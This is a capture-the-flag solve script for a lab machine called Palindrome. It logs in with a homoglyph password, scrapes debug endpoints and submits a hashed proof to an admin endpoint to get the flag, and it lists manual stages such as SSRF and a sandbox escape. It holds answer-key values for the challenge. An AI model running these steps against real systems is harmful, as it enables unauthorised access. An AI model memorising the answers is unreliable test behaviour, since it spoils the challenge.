#!/usr/bin/env python3
"""Palindrome (Dream): automates what is reproducible from outside: stage 1 (login with the homoglyph
password, debug breadcrumbs) and stage 9 (the final proof). Stages 2-8 (bus frames, DNS-rebinding SSRF,
node:vm escape, Kerberos homoglyph, VM + TPM nonce, spectrogram PIN) are manual: see README.md.

usage: python3 solve.py <instance-link | target-ip>                                   # recon only
       python3 solve.py <instance-link | target-ip> --vm-password <decoded> [--pin 4719-8066]
WARNING: a wrong proof trips the canary and burns the instance. Only submit a password you decoded.
Run while connected to the lab VPN.  (pip install requests)"""
import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import argparse, hashlib, re
import requests, urllib3
import instance

urllib3.disable_warnings()


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("instance"); ap.add_argument("--vm-password"); ap.add_argument("--pin", default="4719-8066")
    a = ap.parse_args()
    ip = instance.vpn_target(a.instance)
    base = f"https://{ip}"
    s = requests.Session(); s.verify = False; s.headers["Host"] = "palindrome.htb"
    print(f"[*] edge https://palindrome.htb -> {ip}")

    # stage 1: the starting credential contains a Cyrillic 'е' (U+0435)
    r = s.post(f"{base}/portal/login", json={"user": "pilot.ramirez", "pass": "Climb3-Rot@te-Dеscent"}, timeout=15)
    print(f"[1] login pilot.ramirez (homoglyph password): HTTP {r.status_code} {re.sub('<[^>]+>', ' ', r.text).strip()[:80]}")
    dbg = s.get(f"{base}/portal/_debug", timeout=15).text
    print("[1] /portal/_debug: " + " | ".join(l.strip() for l in dbg.splitlines() if "/_debug/frame" in l or "ws://" in l)[:220])
    frames = "".join(s.get(f"{base}/portal/_debug/frame-{x}", timeout=15).text for x in "abc")
    print(f"[2] frame fragments: {frames}")

    if not a.vm_password:
        print("[*] stages 2-8 are manual (README.md). Re-run with --vm-password <decoded> to submit the proof.")
        return
    proof = hashlib.sha256((a.vm_password + a.pin).encode()).hexdigest()
    print(f"[9] proof = sha256(vm_password + '{a.pin}') = {proof}")
    r = s.post(f"{base}/portal/_admin/proof", json={"proof": proof}, timeout=15)
    print(f"[9] {r.text[:200]}")
    flag = instance.flag_in(r.text)
    if flag:
        print(f"[+] flag: {flag}")


if __name__ == "__main__":
    main()
